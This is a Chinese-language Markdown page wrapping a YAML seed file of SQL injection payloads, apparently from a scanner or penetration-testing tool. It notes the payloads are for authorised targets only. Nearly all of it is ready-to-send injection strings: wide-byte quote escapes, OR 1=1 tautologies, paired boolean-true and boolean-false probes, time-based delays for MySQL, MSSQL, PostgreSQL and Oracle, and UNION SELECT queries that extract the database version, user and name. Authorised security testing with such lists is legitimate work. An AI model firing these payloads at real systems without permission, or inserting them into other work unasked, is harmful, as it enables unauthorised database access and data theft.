# SQL 注入高级载荷（宽字节与编码变体）

宽字节、二次编码、DBMS 专属与布尔差分补充载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# SQLi 高级 payload：宽字节/二次编码/DBMS 专属变体
seeds:
  sqli:
    error:
      - raw: "1%bf%27"
        ctx: ["numeric"]
      - raw: "%bf%27 OR 1=1-- "
        ctx: ["string"]
      - raw: "1' OR 1=1 AND 1=1-- "
        ctx: ["numeric"]
      - raw: "1' AND 'a'='a'-- "
        ctx: ["numeric"]
      - raw: "1' OR RAND()=RAND()-- "
        ctx: ["numeric"]
      - raw: "1' OR 1=1 ORDER BY 1-- "
        ctx: ["numeric"]
      - raw: "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- "
        ctx: ["string"]
    boolean_true:
      - raw: "1' AND '1'='1'-- "
        ctx: ["numeric"]
      - raw: "' AND (SELECT COUNT(*) FROM information_schema.tables)>0-- "
        ctx: ["string"]
      - raw: "1 AND 1=1 AND 1=1-- "
        ctx: ["numeric"]
      - raw: "' AND 1=1 AND (SELECT 1)=1-- "
        ctx: ["string"]
    boolean_false:
      - raw: "1' AND '1'='2'-- "
        ctx: ["numeric"]
      - raw: "' AND (SELECT COUNT(*) FROM information_schema.tables)<0-- "
        ctx: ["string"]
      - raw: "1 AND 1=1 AND 1=2-- "
        ctx: ["numeric"]
      - raw: "' AND 1=1 AND (SELECT 1)=2-- "
        ctx: ["string"]
    time_mysql:
      - raw: "1' AND SLEEP(3) AND '1'='1"
        dbms: "MySQL"
      - raw: "1 AND SLEEP(3)-- "
        dbms: "MySQL"
      - raw: "' OR 1=1 AND SLEEP(3)#"
        dbms: "MySQL"
    time_mssql:
      - raw: "1'; WAITFOR DELAY '0:0:3'-- "
        dbms: "MSSQL"
      - raw: "'; IF (1=1) WAITFOR DELAY '0:0:3'-- "
        dbms: "MSSQL"
    time_postgres:
      - raw: "1'; SELECT pg_sleep(3)-- "
        dbms: "PostgreSQL"
      - raw: "'; SELECT pg_sleep(3);-- "
        dbms: "PostgreSQL"
    time_oracle:
      - raw: "1' AND DBMS_PIPE.RECEIVE_MESSAGE('x',3)-- "
        dbms: "Oracle"
      - raw: "1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',3)-- "
        dbms: "Oracle"
    union:
      - raw: "' UNION SELECT @@version,2,3-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "1 UNION SELECT user(),2,3-- "
        dbms: "MySQL"
        ctx: ["numeric"]
      - raw: "' UNION SELECT DB_NAME(),2,3-- "
        dbms: "MSSQL"
        ctx: ["string"]
      - raw: "' UNION SELECT current_database(),2,3-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
```

整理自 aimy-skill 的 `payload_seeds/sqli_advanced2.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
